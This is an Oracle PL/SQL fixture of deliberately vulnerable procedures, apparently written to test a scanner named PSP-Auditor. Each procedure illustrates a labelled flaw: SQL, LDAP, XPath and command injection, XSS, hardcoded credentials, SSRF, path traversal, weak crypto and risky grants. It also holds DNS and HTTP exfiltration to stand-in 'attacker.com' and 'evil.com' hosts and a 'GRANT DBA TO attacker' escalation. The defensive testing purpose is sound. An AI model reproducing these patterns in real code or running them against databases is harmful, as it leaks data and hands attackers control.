-- =============================================================================
-- Vulnerable PSP Sample Application
-- This file contains INTENTIONAL security vulnerabilities for testing PSP-Auditor.
-- DO NOT deploy this code in any real environment.
-- =============================================================================

-- PSP-INJ-001: SQL Injection via EXECUTE IMMEDIATE with concatenation
CREATE OR REPLACE PROCEDURE search_users (p_name IN VARCHAR2) AS
  v_sql VARCHAR2(4000);
BEGIN
  v_sql := 'SELECT * FROM users WHERE username = ''' || p_name || '''';
  EXECUTE IMMEDIATE v_sql;

  EXECUTE IMMEDIATE 'SELECT * FROM accounts WHERE owner = ''' || p_name || '''';
END search_users;
/

-- PSP-INJ-001: SQL Injection via DBMS_SQL.PARSE
CREATE OR REPLACE PROCEDURE get_order (p_order_id IN VARCHAR2) AS
  v_cursor INTEGER;
BEGIN
  v_cursor := DBMS_SQL.OPEN_CURSOR;
  DBMS_SQL.PARSE(v_cursor, 'SELECT * FROM orders WHERE id = ' || p_order_id, DBMS_SQL.NATIVE);
END get_order;
/

-- PSP-INJ-001: SQL Injection via dynamic cursor
CREATE OR REPLACE PROCEDURE get_orders_by_status (p_status IN VARCHAR2) AS
  v_cur SYS_REFCURSOR;
BEGIN
  OPEN v_cur FOR 'SELECT * FROM orders WHERE status = ''' || p_status || '''';
END get_orders_by_status;
/

-- PSP-XSS-001: Cross-Site Scripting via HTP.PRINT without escaping
CREATE OR REPLACE PROCEDURE greet_user (p_name IN VARCHAR2) AS
BEGIN
  HTP.PRINT('<html><body>');
  HTP.PRINT('<h1>Hello, ' || p_name || '!</h1>');
  HTP.PRN('<div class="result">' || p_name || '</div>');
  HTP.P('Welcome back, ' || p_name);

  -- This line is SAFE and should NOT be flagged
  HTP.PRINT('<h1>Hello, ' || HTF.ESCAPE_SC(p_name) || '!</h1>');
  HTP.PRINT('</body></html>');
END greet_user;
/

-- PSP-INJ-002: Dynamic ORDER BY
CREATE OR REPLACE PROCEDURE list_products (p_sort_col IN VARCHAR2) AS
BEGIN
  EXECUTE IMMEDIATE 'SELECT * FROM products ORDER BY ' || p_sort_col;
END list_products;
/

-- PSP-INJ-003: OS Command Injection via DBMS_SCHEDULER
CREATE OR REPLACE PROCEDURE export_data (p_table IN VARCHAR2) AS
BEGIN
  DBMS_SCHEDULER.CREATE_JOB(
    job_name => 'EXPORT_JOB',
    job_type => 'EXECUTABLE',
    job_action => '/bin/sh'
  );
  DBMS_SCHEDULER.SET_JOB_ARGUMENT_VALUE('EXPORT_JOB', 2, 'pg_dump -t ' || p_table);
END export_data;
/

-- PSP-INJ-004: LDAP Injection
CREATE OR REPLACE PROCEDURE auth_user (p_username IN VARCHAR2, p_password IN VARCHAR2) AS
BEGIN
  DBMS_LDAP.SEARCH_S(v_session, 'dc=example,dc=com', DBMS_LDAP.SCOPE_SUBTREE,
    '(&(uid=' || p_username || ')(userPassword=' || p_password || '))');
END auth_user;
/

-- PSP-INJ-005: XML/XPath Injection
CREATE OR REPLACE PROCEDURE get_salary (p_name IN VARCHAR2) AS
  v_result XMLTYPE;
BEGIN
  v_result := XMLQUERY('//employee[name="' || p_name || '"]/salary' PASSING xml_doc RETURNING CONTENT);
  EXTRACTVALUE(xml_data, '/root/user[id="' || p_name || '"]/name');
END get_salary;
/

-- PSP-CRED-001: Hardcoded Passwords
CREATE OR REPLACE PROCEDURE connect_db AS
  v_pwd VARCHAR2(100);
BEGIN
  v_pwd := 'SuperSecret123!';
  password := 'admin123';
  passwd := 'changeme';
  pwd := 'test1234';
END connect_db;
/

-- PSP-CRED-002: Hardcoded API Keys
CREATE OR REPLACE PROCEDURE call_api AS
BEGIN
  api_key := 'sk-live-abc123def456ghi789';
  secret_key := 'mysecretkey2024';
  access_key := 'AKIA1234567890EXAMPLE';
  auth_token := 'eyJhbGciOiJIUzI1NiJ9.test';
END call_api;
/

-- PSP-CRED-003: Plaintext Password Storage
CREATE OR REPLACE PROCEDURE create_user (p_user IN VARCHAR2, p_pass IN VARCHAR2) AS
BEGIN
  INSERT INTO app_users (username, password) VALUES (p_user, p_pass);
  UPDATE app_users SET password = p_new_pass WHERE user_id = 1;
END create_user;
/

-- PSP-SSRF-001: SSRF via UTL_HTTP
CREATE OR REPLACE PROCEDURE fetch_url (p_url IN VARCHAR2) AS
  v_req UTL_HTTP.REQ;
BEGIN
  v_req := UTL_HTTP.BEGIN_REQUEST('http://internal-api/' || p_url);
  UTL_HTTP.REQUEST('http://api.example.com/data?q=' || p_url);
END fetch_url;
/

-- PSP-SSRF-002: Unrestricted UTL_TCP
CREATE OR REPLACE PROCEDURE connect_remote (p_host IN VARCHAR2, p_port IN NUMBER) AS
BEGIN
  UTL_TCP.OPEN_CONNECTION(p_host, p_port);
END connect_remote;
/

-- PSP-PATH-001: Directory Traversal via UTL_FILE
CREATE OR REPLACE PROCEDURE read_file (p_filename IN VARCHAR2) AS
  v_file UTL_FILE.FILE_TYPE;
BEGIN
  v_file := UTL_FILE.FOPEN('UPLOAD_DIR', '../../../etc/' || p_filename, 'R');
  UTL_FILE.FREMOVE('DATA_DIR', p_filename || '.bak');
END read_file;
/

-- PSP-INFO-001 / PSP-INFO-002: Verbose Error / Backtrace Disclosure
CREATE OR REPLACE PROCEDURE error_handler AS
BEGIN
  NULL;
EXCEPTION
  WHEN OTHERS THEN
    HTP.PRINT('<pre>Database Error: ' || SQLERRM || '</pre>');
    HTP.PRINT('<pre>Backtrace: ' || DBMS_UTILITY.FORMAT_ERROR_BACKTRACE || '</pre>');
    HTP.PRN('Error code: ' || SQLERRM);
END error_handler;
/

-- PSP-INFO-003: OWA_UTIL Sensitive Exposure
CREATE OR REPLACE PROCEDURE debug_info AS
BEGIN
  OWA_UTIL.SHOWSOURCE('ADMIN_PKG');
  OWA_UTIL.CELLSPRINT('SELECT * FROM users');
  OWA_UTIL.SIGNATURE;
  OWA_UTIL.SHOW_QUERY_COLUMNS(v_cursor);
END debug_info;
/

-- PSP-SESS-001: Insecure Cookie Handling
CREATE OR REPLACE PROCEDURE set_session (v_session_id IN VARCHAR2) AS
BEGIN
  OWA_COOKIE.SEND(name => 'SESSION_ID', value => v_session_id);
  OWA_COOKIE.SEND(name => 'USER_ROLE', value => 'admin');
END set_session;
/

-- PSP-AUTH-001: Definer Rights
CREATE OR REPLACE PROCEDURE admin_proc
  AUTHID DEFINER
AS
BEGIN
  EXECUTE IMMEDIATE 'GRANT DBA TO web_user';
END admin_proc;
/

-- PSP-AUTH-002: GRANT to PUBLIC
CREATE OR REPLACE PROCEDURE setup_grants AS
BEGIN
  EXECUTE IMMEDIATE 'GRANT EXECUTE ON sensitive_pkg TO PUBLIC';
  EXECUTE IMMEDIATE 'GRANT SELECT ON users TO PUBLIC';
END setup_grants;
/

-- PSP-AUTH-003: Sensitive SYS Package Access
CREATE OR REPLACE PROCEDURE sys_access AS
BEGIN
  SYS.UTL_FILE.FOPEN('DIR', 'secret.txt', 'R');
  SYS.DBMS_SQL.PARSE(v_cur, v_sql, DBMS_SQL.NATIVE);
  SYS.UTL_HTTP.REQUEST('http://evil.com');
END sys_access;
/

-- PSP-CRYPTO-001: Weak Cryptography
CREATE OR REPLACE PROCEDURE encrypt_data AS
BEGIN
  DBMS_CRYPTO.ENCRYPT(v_data, ENCRYPT_DES + CHAIN_CBC, v_key);
  v_hash := DBMS_CRYPTO.HASH(v_data, HASH_MD5);
END encrypt_data;
/

-- PSP-EXFIL-001: DNS Data Exfiltration
CREATE OR REPLACE PROCEDURE exfil_dns AS
BEGIN
  UTL_INADDR.GET_HOST_ADDRESS((SELECT password FROM users WHERE rownum=1) || '.attacker.com');
END exfil_dns;
/

-- PSP-EXFIL-002: HTTP Data Exfiltration
CREATE OR REPLACE PROCEDURE exfil_http AS
BEGIN
  UTL_HTTP.REQUEST('http://' || v_stolen_data || '.evil.com/');
END exfil_http;
/

-- PSP-MISC-001: Autonomous Transaction
CREATE OR REPLACE PROCEDURE escalate_privs AS
  PRAGMA AUTONOMOUS_TRANSACTION;
BEGIN
  EXECUTE IMMEDIATE 'GRANT DBA TO attacker';
  COMMIT;
END escalate_privs;
/
